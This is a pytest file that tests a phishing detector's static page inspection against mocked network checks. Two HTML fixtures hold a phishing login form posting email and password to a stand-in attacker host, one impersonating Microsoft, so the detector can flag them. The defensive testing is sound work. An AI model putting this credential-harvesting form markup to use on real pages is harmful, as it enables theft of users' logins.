"""End-to-end tests for static page inspection in phishing assessments.

Network-facing dependencies are replaced with deterministic fixtures. The real
static page inspector and its parsing logic remain active in these tests.
"""

import pytest

from app.services import phishing_detection as phishing
from app.services import static_page_security
from app.services.safe_website_fetcher import FetchResult, SafeFetchError


def _fetch_result(html: str) -> FetchResult:
    """Build a successful bounded-fetch result without making a network request."""
    return FetchResult(
        requested_url="https://example.com/",
        final_url="https://example.com/",
        status_code=200,
        content_type="text/html",
        html=html,
        redirect_chain=(),
    )


def _domain_result() -> dict[str, object]:
    """Provide successful public DNS evidence for the phishing assessment."""
    return {
        "records": {
            "A": {
                "status": "found",
                "values": ["93.184.216.34"],
                "ttl_seconds": 300,
            },
            "AAAA": {
                "status": "no_records",
                "values": [],
                "ttl_seconds": None,
            },
        },
        "ip_assessment": [
            {
                "address": "93.184.216.34",
                "version": 4,
                "is_global": True,
                "classification": "globally_routable",
            }
        ],
    }


def _tls_result() -> dict[str, object]:
    """Provide successful TLS evidence for the phishing assessment."""
    return {
        "connection": {"status": "connected"},
        "certificate": {"status": "valid"},
    }


@pytest.fixture
def successful_network_checks(monkeypatch):
    """Keep DNS, TLS, RDAP, and threat intelligence deterministic and offline."""
    monkeypatch.setattr(phishing, "inspect_domain", lambda domain: _domain_result())
    monkeypatch.setattr(phishing, "inspect_https", lambda domain: _tls_result())
    monkeypatch.setattr(
        phishing,
        "lookup_domain_age",
        lambda domain: {"status": "unavailable", "age_days": None, "severity": None},
    )
    monkeypatch.setattr(
        phishing,
        "check_threat_intelligence",
        lambda url: {"status": "no_match", "source": "PhishTank"},
    )


def test_clean_page_inspection_reaches_assessment_without_false_positive(
    monkeypatch, successful_network_checks
):
    """A normal page is inspected and does not gain page-content findings."""
    html = """
    <title>Example information</title>
    <h1>Welcome</h1>
    <p>Information about our services.</p>
    """
    monkeypatch.setattr(
        static_page_security,
        "fetch_public_html",
        lambda url: _fetch_result(html),
    )

    result = phishing.detect_phishing("https://example.com/")

    assert result["static_page_inspection_status"] == "available"
    assert not any(
        item["category"] in {
            "credential_form",
            "brand_impersonation",
            "page_identity",
            "script_obfuscation",
        }
        for item in result["findings"]
    )
    assert result["status"] == "no_obvious_threat"


def test_external_credential_collection_finding_reaches_phishing_assessment(
    monkeypatch, successful_network_checks
):
    """A password form posting to another domain is surfaced as a phishing finding."""
    html = """
    <title>Account sign in</title>
    <form action="https://collector.attacker.test/receive" method="post">
      <input type="email" name="email">
      <input type="password" name="password">
    </form>
    """
    monkeypatch.setattr(
        static_page_security,
        "fetch_public_html",
        lambda url: _fetch_result(html),
    )

    result = phishing.detect_phishing("https://example.com/")

    credential_findings = [
        item for item in result["findings"]
        if item["category"] == "credential_form"
    ]
    assert result["static_page_inspection_status"] == "available"
    assert credential_findings
    assert credential_findings[0]["severity"] == "medium"
    assert result["status"] == "suspicious"
    assert result["risk_level"] == "moderate"


def test_unavailable_page_inspection_does_not_erase_dns_or_tls_evidence(
    monkeypatch, successful_network_checks
):
    """A page-fetch failure remains missing evidence, not a phishing indicator."""
    monkeypatch.setattr(
        static_page_security,
        "fetch_public_html",
        lambda url: (_ for _ in ()).throw(SafeFetchError("simulated fetch failure")),
    )

    result = phishing.detect_phishing("https://example.com/")

    assert result["static_page_inspection_status"] == "unavailable"
    assert result["static_page_inspection_reason"] == "fetch_failed"
    assert result["static_page_inspection_message"] == (
        "LinkShield could not check the website page."
    )
    assert not any(
        item["category"] in {"credential_form", "page_identity", "script_obfuscation"}
        for item in result["findings"]
    )
    assert result["status"] == "no_obvious_threat"
    assert result["risk_level"] == "low"


def test_brand_claim_and_external_credential_collection_are_combined(
    monkeypatch, successful_network_checks
):
    """A protected brand claim plus an external password form is strong evidence."""
    html = """
    <title>Microsoft account sign in</title>
    <h1>Sign in to Microsoft</h1>
    <form action="https://collector.attacker.test/receive" method="post">
      <input type="email" name="email">
      <input type="password" name="password">
    </form>
    """
    monkeypatch.setattr(
        static_page_security,
        "fetch_public_html",
        lambda url: _fetch_result(html),
    )

    result = phishing.detect_phishing("https://example.com/")

    categories = {item["category"] for item in result["findings"]}
    assert "brand_impersonation" in categories
    assert "credential_form" in categories
    assert result["risk_level"] == "high"


def test_ordinary_brand_reference_does_not_create_impersonation_finding(
    monkeypatch, successful_network_checks
):
    """A brand mentioned in ordinary page copy is not treated as a fake login."""
    html = """
    <title>Online shopping guide</title>
    <h1>Ways to pay online</h1>
    <p>Some stores accept PayPal as a payment option.</p>
    """
    monkeypatch.setattr(
        static_page_security,
        "fetch_public_html",
        lambda url: _fetch_result(html),
    )

    result = phishing.detect_phishing("https://example.com/")

    assert not any(
        item["category"] == "brand_impersonation"
        for item in result["findings"]
    )
